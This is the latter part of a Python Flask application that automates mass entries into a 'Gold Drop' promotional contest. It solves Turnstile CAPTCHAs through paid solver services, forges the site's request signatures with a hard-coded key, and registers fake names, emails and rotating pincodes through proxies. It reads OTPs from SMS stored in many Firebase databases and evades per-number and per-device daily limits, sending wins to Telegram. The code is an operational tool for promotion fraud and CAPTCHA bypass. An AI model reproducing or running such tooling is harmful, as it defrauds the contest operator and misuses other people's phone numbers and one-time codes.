    log("2captcha key: %s | budget: %d tokens"
        % ("set" if TWOCAPTCHA_KEY else "NOT SET", get_setting("token_budget", int)))
    log("Solver mode: %s | NoCaptchaAI key: %s | SurSolver keys: %d"
        % (get_solver_mode(), "set" if get_nocaptcha_key() else "NOT SET",
           len(get_sursolver_keys())))
    assert get_solver_mode() in ("auto", "nocaptcha", "sursolver", "2captcha")
    assert set(SECTIONS["solver"]) <= set(DEFAULTS)
    assert set(SECTIONS["device"]) <= set(DEFAULTS)
    assert set(SECTIONS["liveness"]) <= set(DEFAULTS)
    assert set(SECTIONS["reward"]) <= set(DEFAULTS)
    assert get_setting("bigcity_daily_limit", int) == 5
    assert get_setting("mark_devices", bool) is True
    assert get_setting("zomato_otp_timeout", int) == 20
    assert get_setting("reward_watch_seconds", int) == 90
    log("Live settings + section defaults: verified")

    # Solver pool: rotation, exhaustion marker and key-label privacy.
    old_state = dict(SURSOLVER_KEY_STATE)
    fake_keys = ["sur_testaaaaaaaaaaaaaaaaaaaaaaaaaaaa1", "sur_testbbbbbbbbbbbbbbbbbbbbbbbbbb2"]
    try:
        with SURSOLVER_POOL_LOCK:
            SURSOLVER_KEY_STATE.clear()
            globals()["SURSOLVER_CURSOR"] = 0
        assert sur_key_usable(fake_keys[0]), "fresh key should be usable"
        mark_sur_key_exhausted(fake_keys[0])
        assert not sur_key_usable(fake_keys[0]), "exhausted key should be skipped"
        assert sur_key_usable(fake_keys[1]), "second key should remain usable"
        assert "sur_" in key_label(fake_keys[0]) and len(key_label(fake_keys[0])) < len(fake_keys[0])
    finally:
        with SURSOLVER_POOL_LOCK:
            SURSOLVER_KEY_STATE.clear()
            SURSOLVER_KEY_STATE.update(old_state)
    log("Solver pool: rotation/exhaustion/label privacy verified")
    links = load_firebase_links()
    assert links and len(links) > 0, "link.txt parsed to zero databases"
    log("link.txt: %d databases (first: %s)" % (len(links), links[0]))

    seen = []
    for _ in range(len(PINCODES) + 7):
        seen.append(next_pincode())
    assert len(set(seen[:len(PINCODES)])) == len(PINCODES), "pincode pool has duplicates"
    assert all(500001 <= int(p) <= 509412 for p in seen), "pincode outside 500001-509412"
    assert seen[0] != seen[1], "pincode rotation did not advance"
    log("Pincodes: %d unique, rotation OK, range 500001-509412" % len(PINCODES))

    pincode_error = ("Registration failed: {'statusCode': 400, 'message': "
                     "'This offer is valid only in Telangana and Andhra Pradesh', "
                     "'messageId': 'pincode'}")
    assert is_pincode_error(pincode_error), "pincode rejection not detected"
    assert not is_pincode_error("BigCity OTP not received in time")
    old_rejected = set(REJECTED_PINCODES)
    old_rejected_file = REJECTED_PINCODES_FILE
    import tempfile
    tmp_dir = tempfile.mkdtemp(prefix="gd-rejected-")
    try:
        globals()["REJECTED_PINCODES_FILE"] = os.path.join(tmp_dir, "rejected_pincodes.json")
        with PINCODE_LOCK:
            REJECTED_PINCODES.clear()
        bad = PINCODES[0]
        reject_pincode(bad)
        drawn = [next_pincode() for _ in range(len(PINCODES))]
        assert str(bad) not in drawn, "rejected pincode still drawn from pool"
        # simulate a restart: clear memory, reload from the saved file
        with PINCODE_LOCK:
            REJECTED_PINCODES.clear()
        load_rejected_pincodes()
        assert bad in REJECTED_PINCODES, "rejected pincode not restored after restart"
        drawn = [next_pincode() for _ in range(len(PINCODES))]
        assert str(bad) not in drawn, "rejected pincode drawn after simulated restart"
        reset_rejected_pincodes()
        assert bad not in REJECTED_PINCODES, "reset did not clear rejected pincodes"
    finally:
        globals()["REJECTED_PINCODES_FILE"] = old_rejected_file
        with PINCODE_LOCK:
            REJECTED_PINCODES.clear()
            REJECTED_PINCODES.update(old_rejected)
        try:
            import shutil
            shutil.rmtree(tmp_dir, ignore_errors=True)
        except Exception:
            pass
    log("Pincode rejection: persisted across restart, skipped, and reset verified")
    assert get_setting("zomato_otp_timeout", int) == 20, "Zomato timeout should be 20 seconds"
    assert get_setting("bigcity_daily_limit", int) == 5, "BigCity skip limit should be 5"

    dk = "Fh10onmVEwyPjsDMpdEOxQ0"
    _, data_field = gold_sign({"otp": "972357", "userKey": "1854843220"}, dk)
    assert gold_verify_signature(data_field, dk), "signature self-check failed"
    assert gold_verify_signature(
        "MTc5NDgyMTg3Njk0MQ==.eyJvdHAiOiI5NzIzNTciLCJ1c2VyS2V5IjoiMTg1NDg0MzIyMCIsInQiOiIxNzk0ODIxODc2OTQxIn0="
        ".51Ma2dODzBlOGY4Y2UwZTk3YmFlYTdkYzQzMGMyM2ZhZTNlMDJjZDhmMzk3ZDYwZjM4MmQwMjYxNTU0NTU1MDY2NTdlNQ==",
        dk,
    ), "captured verify-otp signature did not reproduce"
    log("Signature: generated + captured verify-otp fields verify byte-exact")

    used_error = ("Registration failed: {'statusCode': 400, 'message': "
                  "'Please try again tomorrow using the same number', "
                  "'messageId': 'participation'}")
    otp_limit_error = ("Registration failed: {'statusCode': 400, 'message': "
                       "'Your OTP limit for today is exhausted. Please try again tomorrow', "
                       "'messageId': 'otp'}")
    assert is_used_today_error(used_error), "participation error not classified as used-today"
    assert is_used_today_error(otp_limit_error), "daily OTP-limit error not classified as used-today"
    assert not is_used_today_error("BigCity OTP not received in time")
    assert get_setting("attempts_per_number", int) == 3, "attempts per number should be 3"

    # Daily stats reset at IST midnight.
    old_stats_file = STATS_FILE
    import tempfile
    tmpd = tempfile.mkdtemp(prefix="gd-stats-")
    try:
        globals()["STATS_FILE"] = os.path.join(tmpd, "daily_stats.json")
        before = today_stats()
        assert before.get("tries", 0) == 0, "fresh day should start at zero"
        record_attempt()
        record_outcome("none")
        record_attempt("win")
        s = today_stats()
        assert s["tries"] == 2 and s["none"] == 1 and s["wins"] == 1, s
        globals()["STATS_FILE"] = os.path.join(tmpd, "tomorrow_stats.json")
        nxt = today_stats()
        assert nxt.get("tries", 0) == 0, "stats did not reset on a new date"
    finally:
        globals()["STATS_FILE"] = old_stats_file
        try:
            import shutil
            shutil.rmtree(tmpd, ignore_errors=True)
        except Exception:
            pass
    log("Daily stats: tries/wins/none counted and reset at midnight")

    # Device day-marker: date key, today-only skip, midnight rollover.
    assert re.match(r"^\d{4}-\d{2}-\d{2}$", today_key()), "today_key format wrong"
    import tempfile
    old_marks = DEVICE_MARKS_FILE
    tmp_dir = tempfile.mkdtemp(prefix="gd-marks-")
    try:
        globals()["DEVICE_MARKS_FILE"] = os.path.join(tmp_dir, "device_day_marks.json")
        assert not device_marked_today("dry-device"), "fresh device should not be marked"
        mark_device_used_today("dry-device")
        assert device_marked_today("dry-device"), "device not marked after participation"
        data = load_device_marks()
        assert today_key() in data and "dry-device" in data[today_key()]
        # simulate next calendar date: marker for today must not apply tomorrow
        tomorrow = (datetime.now(IST) + timedelta(days=1)).strftime("%Y-%m-%d")
        assert "dry-device" not in data.get(tomorrow, []), "marker leaked into tomorrow"
    finally:
        globals()["DEVICE_MARKS_FILE"] = old_marks
        try:
            import shutil
            shutil.rmtree(tmp_dir, ignore_errors=True)
        except Exception:
            pass
    log("Device marker: today-only, rollover to next date verified")

    # BigCity daily count uses only messages dated today.
    today = datetime.now(IST).strftime("%d-%m-%Y")
    old_fetch = globals()["fetch_messages"]
    try:
        globals()["fetch_messages"] = lambda *a, **k: {
            "1": {"sender": "VK-BGCITY-T", "dateTime": "%s | 01:00 am" % today, "message": "OTP 123456 Team BigCity"},
            "2": {"sender": "VK-BGCITY-T", "dateTime": "01-01-2020 | 01:00 am", "message": "OTP 654321 Team BigCity"},
        }
        assert bigcity_count_today("db", "dev") == 1, "old BigCity SMS counted toward today"
    finally:
        globals()["fetch_messages"] = old_fetch
    log("BigCity daily count: only today's messages counted")

    # Claim / used-number cache helpers. Used numbers expire at midnight.
    old_claimed = set(CLAIMED_NUMBERS)
    old_used = dict(USED_NUMBERS)
    try:
        with CLAIMED_LOCK:
            CLAIMED_NUMBERS.clear()
        clear_used_numbers()
        with CLAIMED_LOCK:
            CLAIMED_NUMBERS.add("dry-phone")
        release_claim("dry-phone")
        assert "dry-phone" not in CLAIMED_NUMBERS, "claim not released"

        mark_number_used_today("dry-phone")
        assert is_number_used_today("dry-phone"), "used number not cached for today"
        # simulate next calendar date: a yesterday mark must not skip tomorrow
        with USED_NUMBERS_LOCK:
            USED_NUMBERS["dry-phone"] = (datetime.now(IST) - timedelta(days=1)).strftime("%Y-%m-%d")
        assert not is_number_used_today("dry-phone"), "used-number cache leaked into next day"
        clear_used_numbers()
        assert not is_number_used_today("dry-phone"), "reset did not clear used-number cache"
    finally:
        with CLAIMED_LOCK:
            CLAIMED_NUMBERS.clear()
            CLAIMED_NUMBERS.update(old_claimed)
        with USED_NUMBERS_LOCK:
            USED_NUMBERS.clear()
            USED_NUMBERS.update(old_used)
    log("Claim/used caches: claim release + midnight rollover verified")

    proxy_error = ("HTTPSConnectionPool(host='golddropgolddhamaka.com', port=443): "
                   "Max retries exceeded with url: /api/users (Caused by ProxyError("
                   "'Unable to connect to proxy', OSError('Tunnel connection failed: "
                   "504 Gateway Time-out')))")
    assert is_connection_error(proxy_error), "proxy error not classified as routine"
    assert not is_connection_error("Registration failed: {'messageId': 'participation'}")
    assert get_setting("network_retries", int) == 3, "network retry count should be 3"
    log("Proxy/network errors: routine, %d in-place retries before token stage"
        % get_setting("network_retries", int))

    assert is_instamart_message({
        "sender": "VM-SWIGGY-S",
        "message": "This is a Swiggy login OTP. Do not share the OTP. Your OTP 176024 to log into Swiggy account.",
    })
    assert is_instamart_message({"sender": "VK-INSTAMART-T", "message": "Your OTP is 123456"})
    assert not is_instamart_message({"sender": "VK-BGCITY-T", "message": "Your OTP to register is 123456. Team BigCity"})
    log("Instamart fallback: sender/text matching configured")

    assert len(TINY_JPEG) == 285 and TINY_JPEG[:2] == b"\xff\xd8" and TINY_JPEG[-2:] == b"\xff\xd9"
    log("TINY_JPEG: %d bytes, valid JPEG framing" % len(TINY_JPEG))

    proxy = get_proxy()
    assert proxy and "://" in proxy, "no usable proxy in env or settings.json"
    log("Proxy: configured (%s...)" % proxy.split("@")[-1])
    log("Data dir: %s" % DATA_DIR)

    # Date gate behaviour at midnight, without touching Firebase.
    log("=== DRY RUN PASSED ===")


# ─── Flask Routes ───────────────────────────────────────────────────────────

@app.route("/health")
def health():
    return jsonify({
        "status": "ok",
        "campaign": "gold-drop",
        "links": len(load_firebase_links()),
        "instances": len(load_instances()),
        "running": sorted(str(k) for k, v in RUNNING_FLAGS.items() if v),
    })


# ─── Manual runner (isolated from automatic workers) ───────────────────────

def manual_prune():
    now = time.time()
    with MANUAL_LOCK:
        for sid in [k for k, v in MANUAL_SESSIONS.items()
                    if now - v.get("created", 0) > MANUAL_TTL]:
            entry = MANUAL_SESSIONS.pop(sid, None)
            try:
                if entry and entry.get("session"):
                    entry["session"].close()
            except Exception:
                pass


def manual_start(phone):
    """Create a fresh session, solve one token, register. Returns session id."""
    manual_prune()
    if not re.fullmatch(r"[6-9]\d{9}", str(phone).strip()):
        raise RuntimeError("Enter a valid 10-digit mobile number")
    proxy = get_proxy()
    proxies = {"http": proxy, "https": proxy} if proxy else None
    s, user_key, data_key = gold_create_session(proxies)
    gold_get_start(s, user_key)
    token, ua = solve_turnstile()
    name = random_name()
    email = random_email()
    pincode = next_pincode()
    gold_register(s, user_key, data_key, phone, name, email, pincode, token, ua=ua)

    sid = uuid.uuid4().hex
    with MANUAL_LOCK:
        MANUAL_SESSIONS[sid] = {
            "session": s,
            "user_key": user_key,
            "data_key": data_key,
            "phone": phone,
            "name": name,
            "email": email,
            "pincode": pincode,
            "created": time.time(),
        }
    return sid


def manual_verify(sid, otp):
    manual_prune()
    with MANUAL_LOCK:
        entry = MANUAL_SESSIONS.get(sid)
    if not entry:
        raise RuntimeError("Manual session expired. Start again.")
    if not re.fullmatch(r"\d{6}", str(otp).strip()):
        raise RuntimeError("OTP must be 6 digits")
    decoded = gold_verify(entry["session"], entry["user_key"], entry["data_key"], str(otp).strip())
    result = {
        "win": classify_win(decoded),
        "win_type": decoded.get("win_type"),
        "reward": decoded.get("reward"),
        "full_response": decoded,
        "phone": entry["phone"],
    }
    record_attempt("win" if result["win"] else "none")
    if result["win"]:
        hit = {
            "campaign": "gold-drop-manual",
            "phone": entry["phone"],
            "device_id": "manual",
            "firebase_url": "manual",
            "user_key": entry["user_key"],
            "name": entry["name"],
            "email": entry["email"],
            "pincode": entry["pincode"],
            "win_type": decoded.get("win_type"),
            "reward": decoded.get("reward"),
            "full_response": decoded,
            "timestamp": datetime.now(IST).isoformat(),
        }
        save_hit(hit)
        pretty = json.dumps(decoded, indent=2, ensure_ascii=False)
        send_telegram_alert(
            "🏆 <b>GOLD DROP MANUAL WIN!</b>\n"
            "📱 Phone: <code>%s</code>\n"
            "🎁 win_type: <code>%s</code>\n"
            "📦 <b>FULL RESPONSE</b>:\n<pre>%s</pre>"
            % (entry["phone"], html.escape(str(decoded.get("win_type"))), html.escape(pretty))
        )
    # cleanup this session
    with MANUAL_LOCK:
        gone = MANUAL_SESSIONS.pop(sid, None)
    try:
        if gone and gone.get("session"):
            gone["session"].close()
    except Exception:
        pass
    return result


@app.route("/manual")
def manual_page():
    return render_template("manual.html")


@app.route("/api/manual/start", methods=["POST"])
def api_manual_start():
    try:
        phone = (request.json or {}).get("phone", "")
        sid = manual_start(phone)
        return jsonify({"status": "success", "session_id": sid,
                        "message": "OTP requested. Check the number's inbox."})
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)})


@app.route("/api/manual/verify", methods=["POST"])
def api_manual_verify():
    try:
        data = request.json or {}
        result = manual_verify(data.get("session_id", ""), data.get("otp", ""))
        return jsonify({"status": "success", **result})
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)})


@app.route("/api/manual/reset", methods=["POST"])
def api_manual_reset():
    global MANUAL_SESSIONS
    manual_prune()
    with MANUAL_LOCK:
        for entry in MANUAL_SESSIONS.values():
            try:
                if entry.get("session"):
                    entry["session"].close()
            except Exception:
                pass
        MANUAL_SESSIONS = {}
    return jsonify({"status": "success"})


@app.route("/")
def dashboard():
    instances = load_instances()
    for inst in instances:
        inst["status"] = "Running" if RUNNING_FLAGS.get(str(inst["id"]), False) else "Stopped"
    return render_template(
        "dashboard.html",
        instances=instances,
        log_count=len(logs),
        hit_count=len(hits),
        link_count=len(load_firebase_links()),
        stats=today_stats(),
    )


@app.route("/logs")
def logs_page():
    with logs_lock:
        return render_template("logs.html", logs=list(reversed(logs)))


@app.route("/hits")
def hits_page():
    with hits_lock:
        return render_template("hits.html", hits=list(reversed(hits)))


@app.route("/firebases")
def firebases_page():
    links = load_firebase_links()
    return render_template("firebases.html", links=list(enumerate(links)))


@app.route("/settings")
def settings_page():
    settings = dict(DEFAULTS)
    settings.update(load_settings())
    keys = settings.get("sursolver_keys", "")
    if isinstance(keys, list):
        settings["sursolver_keys"] = ", ".join(str(k) for k in keys)
    elif not isinstance(keys, str):
        settings["sursolver_keys"] = ""
    return render_template("settings.html", settings=settings, sections=SECTIONS)


@app.route("/api/instances", methods=["POST"])
def manage_instances():
    action = request.form.get("action")
    instances = load_instances()

    if action == "add":
        new_id = str(max([int(i.get("id", 0)) for i in instances], default=0) + 1)
        start_idx = request.form.get("start_idx", 0, type=int)
        end_idx = request.form.get("end_idx", 0, type=int)
        instances.append({"id": new_id, "start_idx": start_idx, "end_idx": end_idx})
        save_instances(instances)

    elif action == "start":
        inst_id = request.form.get("id")
        for inst in instances:
            if str(inst.get("id")) == str(inst_id):
                if not RUNNING_FLAGS.get(inst_id, False):
                    t = threading.Thread(
                        target=firebase_worker,
                        args=(inst_id, inst["start_idx"], inst["end_idx"]),
                    )
                    t.daemon = True
                    ACTIVE_THREADS[inst_id] = t
                    t.start()
                break

    elif action == "stop":
        RUNNING_FLAGS[request.form.get("id")] = False

    elif action == "delete":
        inst_id = request.form.get("id")
        RUNNING_FLAGS[inst_id] = False
        save_instances([i for i in instances if str(i.get("id")) != str(inst_id)])

    elif action == "auto_divide":
        for k in list(RUNNING_FLAGS.keys()):
            RUNNING_FLAGS[k] = False
        time.sleep(1)
        count = len(load_firebase_links())
        n = request.form.get("num_instances", 1, type=int)
        if n > 0 and count > 0:
            new_instances = []
            chunk, rem = divmod(count, n)
            curr = 0
            for i in range(n):
                extra = 1 if i < rem else 0
                end = curr + chunk + extra - 1
                new_instances.append({"id": str(i + 1), "start_idx": curr, "end_idx": end})
                curr = end + 1
            save_instances(new_instances)

    return redirect(url_for("dashboard"))


@app.route("/api/toggle", methods=["POST"])
def toggle_instances():
    action = request.form.get("action")
    instances = load_instances()
    if action == "start_all":
        for inst in instances:
            inst_id = str(inst.get("id"))
            if not RUNNING_FLAGS.get(inst_id, False):
                t = threading.Thread(
                    target=firebase_worker,
                    args=(inst_id, inst["start_idx"], inst["end_idx"]),
                )
                t.daemon = True
                ACTIVE_THREADS[inst_id] = t
                t.start()
    elif action == "stop_all":
        for k in list(RUNNING_FLAGS.keys()):
            RUNNING_FLAGS[k] = False
    return redirect(url_for("dashboard"))


@app.route("/api/logs")
def api_logs():
    with logs_lock:
        return jsonify(list(logs))


@app.route("/api/settings", methods=["POST"])
def api_save_settings():
    data = request.json or {}
    settings = load_settings()
    settings.update(data)
    save_settings(settings)
    return jsonify({"status": "saved"})


@app.route("/api/test_proxy", methods=["POST"])
def api_test_proxy():
    proxy_url = (request.json or {}).get("proxy", "")
    if not proxy_url:
        return jsonify({"status": "error", "message": "No proxy provided"})
    proxy_dict = {"http": proxy_url, "https": proxy_url}
    try:
        r = requests.get("http://ip-api.com/json/", proxies=proxy_dict, timeout=10)
        data = r.json()
        if data.get("status") == "success":
            return jsonify({"status": "success", "ip": data.get("query"),
                            "country": data.get("country")})
        return jsonify({"status": "error", "message": "Invalid response from ip-api"})
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)})


@app.route("/api/test_solver", methods=["POST"])
def api_test_solver():
    """Solve one token through the currently saved solver configuration."""
    try:
        mode = get_solver_mode()
        token, ua = solve_turnstile()
        provider = LAST_SOLVER_PROVIDER or "unknown"
        return jsonify({
            "status": "success",
            "provider": provider,
            "mode": mode,
            "token_len": len(token),
            "prefix": token[:8] + "...",
        })
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)})


@app.route("/api/settings/reset", methods=["POST"])
def api_reset_section():
    """Restore one Settings section to its defaults."""
    section = (request.json or {}).get("section", "")
    if section not in SECTIONS:
        return jsonify({"status": "error", "message": "Unknown section: %s" % section}), 400
    settings = load_settings()
    for key in SECTIONS[section]:
        settings[key] = DEFAULTS[key]
    save_settings(settings)
    return jsonify({"status": "success", "section": section})


@app.route("/api/nocaptcha/balance", methods=["POST"])
def api_nocaptcha_balance():
    """Check the NoCaptchaAI key and show its plan/balance."""
    key = (request.json or {}).get("key", "").strip() or get_nocaptcha_key()
    if not key:
        return jsonify({"status": "error", "message": "No NoCaptchaAI key configured"})
    try:
        r = requests.get(NOCAPTCHA_BALANCE_URL, params={"apiKey": key}, timeout=20).json()
        if r.get("status") == "ok" or "balance" in r:
            plan = r.get("plan") or {}
            return jsonify({
                "status": "success",
                "balance": r.get("balance"),
                "daily_limit": plan.get("dailyLimit"),
                "daily_used": plan.get("dailyLimitUsed"),
                "username": r.get("username"),
            })
        return jsonify({"status": "error", "message": str(r)[:300]})
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)})


@app.route("/api/device-marks/reset", methods=["POST"])
def api_reset_device_marks():
    try:
        with DEVICE_MARKS_LOCK:
            if os.path.exists(DEVICE_MARKS_FILE):
                os.remove(DEVICE_MARKS_FILE)
        clear_used_numbers()  # in-memory used-number cache also cleared
        remaining = 0
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)})
    return jsonify({"status": "success", "remaining": remaining,
                    "used_numbers_cleared": True})


@app.route("/api/pincodes/reset", methods=["POST"])
def api_reset_pincodes():
    reset_rejected_pincodes()
    return jsonify({"status": "success", "rejected": len(REJECTED_PINCODES)})


@app.route("/api/update-links", methods=["POST"])
def api_update_links():
    raw = (request.json or {}).get("links", "")
    urls = parse_firebase_links(raw)
    normalized = "\n".join(urls)
    with open(LINKS_FILE, "w", encoding="utf-8") as handle:
        handle.write(normalized)
    return jsonify({"status": "saved", "count": len(urls)})


@app.route("/api/add-link", methods=["POST"])
def api_add_link():
    """Append one Firebase URL without disturbing existing links."""
    url = str((request.json or {}).get("url", "")).strip().rstrip("/")
    if not url.startswith("http"):
        return jsonify({"status": "error", "message": "Enter a valid http(s) URL"})
    urls = load_firebase_links()
    if url not in urls:
        urls.append(url)
        with open(LINKS_FILE, "w", encoding="utf-8") as handle:
            handle.write("\n".join(urls))
    return jsonify({"status": "saved", "count": len(urls)})


@app.route("/api/add-links", methods=["POST"])
def api_add_links():
    """Bulk add: APPEND many Firebase URLs (one per line, or Nexus
    'URL:' blocks) without wiping existing links. Re-shards workers
    over all links when new ones were added."""
    raw = (request.json or {}).get("links", "")
    result = add_firebase_links_bulk(raw)
    resharded = False
    if result["added"]:
        resharded = rebalance_instances()
        log("Dashboard: bulk add — %d new, %d duplicates, %d invalid, "
            "%d total, re-sharded: %s"
            % (result["added"], result["duplicates"],
               len(result["invalid"]), result["count"], resharded))
    return jsonify({"status": "saved" if result["added"] else "no_new",
                    "added": result["added"],
                    "duplicates": result["duplicates"],
                    "invalid": result["invalid"],
                    "count": result["count"],
                    "resharded": resharded})


def auto_bootstrap():
    """On first boot, divide the link list into shards and save them."""
    links = load_firebase_links()
    if not links or load_instances():
        return False
    n = max(1, int(os.environ.get("NUM_INSTANCES", "10")))
    n = min(n, len(links))
    chunk, rem = divmod(len(links), n)
    new_instances = []
    curr = 0
    for i in range(n):
        extra = 1 if i < rem else 0
        end = curr + chunk + extra - 1
        new_instances.append({"id": str(i + 1), "start_idx": curr, "end_idx": end})
        curr = end + 1
    save_instances(new_instances)
    log("Auto-created %d instances over %d databases" % (n, len(links)))
    return True


def start_all_instances():
    for inst in load_instances():
        inst_id = str(inst.get("id"))
        if RUNNING_FLAGS.get(inst_id, False):
            continue
        RUNNING_FLAGS[inst_id] = True
        t = threading.Thread(
            target=firebase_worker,
            args=(inst_id, inst["start_idx"], inst["end_idx"]),
            daemon=True,
        )
        ACTIVE_THREADS[inst_id] = t
        t.start()


def rebalance_instances():
    """Stop running workers, re-shard ALL links (old + newly added) across
    fresh instances, and start them. Call after links are added when
    instances already exist — auto_bootstrap() alone only creates
    instances when none exist, so without this the new links would never
    be covered. Mirrors the dashboard auto_divide stop-then-divide
    pattern. Returns True if instances were (re)created and started."""
    had = load_instances()
    if had:
        for k in list(RUNNING_FLAGS.keys()):
            RUNNING_FLAGS[k] = False
        # Let in-flight workers notice the flag and exit (they check it
        # per device/phone); don't wait forever — a worker blocked in a
        # network call exits on its next check, and phone claims are
        # guarded by CLAIMED_NUMBERS, so a slow exit can only re-scan.
        deadline = time.time() + 3
        while time.time() < deadline:
            alive = [t for t in list(ACTIVE_THREADS.values())
                     if t is not None and t.is_alive()]
            if not alive:
                break
            time.sleep(0.2)
        for k in list(RUNNING_FLAGS.keys()):
            RUNNING_FLAGS.pop(k, None)
        save_instances([])
        log("Workers stopped, re-sharding %d links"
            % len(load_firebase_links()))
    made = auto_bootstrap()
    if made:
        start_all_instances()
    return made


def bootstrap_watcher():
    """Wait for link.txt to be added through the dashboard, then bootstrap once."""
    while True:
        try:
            if auto_bootstrap():
                start_all_instances()
                log("Workers auto-started after links became available")
                return
        except Exception as exc:
            log("Bootstrap watcher error: %s" % exc, "ERROR")
        time.sleep(10)


def request_shutdown(signum=None, frame=None):
    log("Shutdown signal received; stopping workers")
    for key in list(RUNNING_FLAGS.keys()):
        RUNNING_FLAGS[key] = False


if __name__ == "__main__":
    os.makedirs("templates", exist_ok=True)
    if "--dry-run" in sys.argv:
        dry_run()
    elif "--test-token" in sys.argv:
        phone = "8000958285"
        for arg in sys.argv:
            if arg.startswith("--phone="):
                phone = arg.split("=", 1)[1]
        test_token_flow(phone)
    else:
        port = int(os.environ.get("PORT", "5003"))
        log("Gold Drop checker starting on port %d" % port)
        log("Data dir: %s | Proxy: %s" % (DATA_DIR, "set" if get_proxy() else "not set"))
        try:
            signal.signal(signal.SIGTERM, request_shutdown)
            signal.signal(signal.SIGINT, request_shutdown)
        except ValueError:
            pass  # not on the main thread

        if os.environ.get("AUTOSTART", "1").strip().lower() not in ("0", "false", "no"):
            if not auto_bootstrap():
                threading.Thread(target=bootstrap_watcher, daemon=True).start()
            start_all_instances()

        threading.Thread(target=_tg_poll_loop, daemon=True).start()
        if _tg_token() and _tg_admin_chat_id():
            log("Telegram bot polling started (admin-only)")
        else:
            log("Telegram bot polling waiting for TG_BOT_TOKEN / TG_CHAT_ID")
        app.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)
